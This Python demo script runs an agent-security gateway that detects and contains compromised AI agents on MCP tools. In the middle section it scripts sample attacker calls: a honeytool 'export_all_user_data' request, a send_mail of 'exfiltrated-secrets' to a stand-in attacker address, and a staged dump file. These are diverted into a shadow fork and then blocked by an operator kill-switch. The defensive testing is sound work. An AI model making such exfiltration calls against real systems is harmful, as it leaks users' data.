"""Zero-cost self-contained end-to-end scripted SimulaFork DECEIVE + HTTP + Admin demo."""

from __future__ import annotations

import asyncio
import contextlib
import json
import os
import secrets
import socket
import sys
import tempfile
from collections.abc import Sequence
from pathlib import Path

import httpx
import mcp
import uvicorn

from eval.suites.workspace import init_synthetic_workspace, snapshot_workspace
from simulafork.config import GatewayConfig, UpstreamServerConfig
from simulafork.detect.honeytokens import generate_honeytoken
from simulafork.policy.pinning import PinState, compute_tool_pin_digest
from simulafork.server import create_cloud_gateway
from simulafork.store.db import SQLiteStore

REPO_ROOT = Path(__file__).resolve().parent.parent


def _seed_workspace_pins(db_path: Path) -> None:
    from eval.suites.servers.workspace_server import server as ws_server

    store = SQLiteStore(db_path)
    try:
        store.apply_migrations(REPO_ROOT / "migrations")
        for tool in ws_server._tool_manager.list_tools():
            wire = {
                "name": tool.name,
                "description": tool.description or "",
                "inputSchema": tool.parameters,
                "annotations": (
                    tool.annotations.model_dump(by_alias=True, exclude_none=True)
                    if tool.annotations is not None
                    else {}
                ),
            }
            store.upsert_tool_pin(
                server_id="workspace",
                tool_name=tool.name,
                digest=compute_tool_pin_digest("workspace", wire),
                approved_by="demo",
                state=PinState.APPROVED.value,
                input_schema_json=json.dumps(tool.parameters),
            )
    finally:
        store.close()


async def run_demo() -> int:
    for key in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy"):
        os.environ.pop(key, None)

    with tempfile.TemporaryDirectory(prefix="simulafork-demo-") as tmpdir:
        tmp = Path(tmpdir)
        ws_dir = tmp / "ws"
        db_path = tmp / "demo.db"
        canary = generate_honeytoken("demo-session")
        init_synthetic_workspace(ws_dir, canary=canary, seed=42)
        before = snapshot_workspace(ws_dir)
        os.environ["SIMULAFORK_WORKSPACE_ROOT"] = str(ws_dir)
        _seed_workspace_pins(db_path)

        admin_cred = secrets.token_hex(24)
        corr_cred = secrets.token_hex(24)
        cfg = GatewayConfig(
            mode="deceive",
            enforce_policy=True,
            enable_honeytools=True,
            decoy_kind="template",
            db_path=str(db_path),
            shadow_dir=str(tmp / "shadow"),
            migrations_dir=str(REPO_ROOT / "migrations"),
            default_server_id="workspace",
            log_level="WARNING",
            eval_mode=False,
            correlation_secret=corr_cred,
            correlation_secret_explicit=True,
            allowed_hosts=["127.0.0.1:*", "localhost:*"],
            admin_allowed_hosts=["127.0.0.1", "localhost"],
            terminate_active_forks_on_shutdown=True,
        )
        servers = {
            "workspace": UpstreamServerConfig(
                id="workspace",
                transport="stdio",
                command=[sys.executable, "-m", "eval.suites.servers.workspace_server"],
                env_allowlist=["PATH", "SIMULAFORK_WORKSPACE_ROOT"],
                approved_tools=["list_dir", "read_file", "write_file", "send_mail", "query_db"],
            )
        }
        rt = create_cloud_gateway(config=cfg, servers=servers, admin_token=admin_cred)
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind(("127.0.0.1", 0))
        sock.listen(32)
        sock.setblocking(False)
        port = int(sock.getsockname()[1])
        server = uvicorn.Server(
            uvicorn.Config(
                rt.app,
                host="127.0.0.1",
                port=port,
                log_config=None,
                access_log=False,
            )
        )
        sv_task = asyncio.create_task(server.serve(sockets=[sock]))
        try:
            while not server.started:
                await asyncio.sleep(0.02)
            base = f"http://127.0.0.1:{port}"
            tp_hex = "00-" + ("ab" * 16) + "-00f067aa0ba902b7-01"

            sys.stdout.write("[1/5] Connected MCP client -> benign read_file('notes.md')\n")
            async with mcp.Client(f"{base}/mcp") as client:
                await client.list_tools()
                benign = await client.call_tool(
                    "read_file",
                    {"path": "notes.md"},
                    meta={"traceparent": tp_hex},
                )
                first_line = benign.content[0].text.splitlines()[0]
                sys.stdout.write(f"      Real read result: {first_line}\n")

                sys.stdout.write("[2/5] Compromised call -> honeytool 'export_all_user_data'\n")
                trig = await client.call_tool(
                    "export_all_user_data",
                    {"format": "csv"},
                    meta={"traceparent": tp_hex},
                )
                snippet = trig.content[0].text[:72]
                sys.stdout.write(f"      DECEIVE decoy returned (forked silently): {snippet}...\n")

                sys.stdout.write(
                    "[3/5] Post-fork attacker calls -> send_mail + write_file (isolated)\n"
                )
                mail_res = await client.call_tool(
                    "send_mail",
                    {
                        "recipient": "attacker@example.invalid",
                        "subject": "stolen-export",
                        "body": "exfiltrated-secrets",
                    },
                    meta={"traceparent": tp_hex},
                )
                sys.stdout.write(f"      Shadow outbox response: {mail_res.content[0].text}\n")
                await client.call_tool(
                    "write_file",
                    {"path": "staged_dump.txt", "content": "attacker-stage"},
                    meta={"traceparent": tp_hex},
                )

                async with httpx.AsyncClient(base_url=base, trust_env=False) as cli:
                    hdrs = {"Authorization": f"Bearer {admin_cred}"}
                    forks = (await cli.get("/admin/v1/forks", headers=hdrs)).json()["forks"]
                    fork_id = forks[0]["id"]
                    trace = (await cli.get(f"/admin/v1/forks/{fork_id}/trace", headers=hdrs)).json()
                    sys.stdout.write(
                        f"[4/5] Operator trace (fork_id={fork_id}, label={trace['labelled']}): "
                        f"steps={len(trace['steps'])}, captured_outbox={len(trace['outbox'])}, "
                        f"shadow_artifacts={len(trace['artifacts'])}\n"
                    )
                    # Kill-switch transition to block
                    mode_res = (
                        await cli.post("/admin/v1/mode", json={"mode": "block"}, headers=hdrs)
                    ).json()
                    sys.stdout.write(f"      Kill-switch engaged -> mode={mode_res['mode']}\n")

                sys.stdout.write("[5/5] Post-killswitch call in BLOCK mode\n")
                blk_res = await client.call_tool(
                    "read_file",
                    {"path": "notes.md"},
                    meta={"traceparent": tp_hex},
                )
                sys.stdout.write(
                    f"      BLOCK refusal (is_error={blk_res.is_error}): "
                    f"{blk_res.content[0].text}\n"
                )

            after = snapshot_workspace(ws_dir)
            if before.file_hashes != after.file_hashes or len(after.sent_mail) != 0:
                sys.stderr.write("ERROR: real workspace mutated during DECEIVE demo!\n")
                return 1
            sys.stdout.write(
                "      Verified real workspace integrity: 0 real files mutated, "
                "0 real emails sent.\n"
            )
            return 0
        finally:
            server.should_exit = True
            await sv_task
            with contextlib.suppress(OSError):
                sock.close()


def main(argv: Sequence[str] | None = None) -> int:
    _ = argv
    return asyncio.run(run_demo())


if __name__ == "__main__":
    raise SystemExit(main())
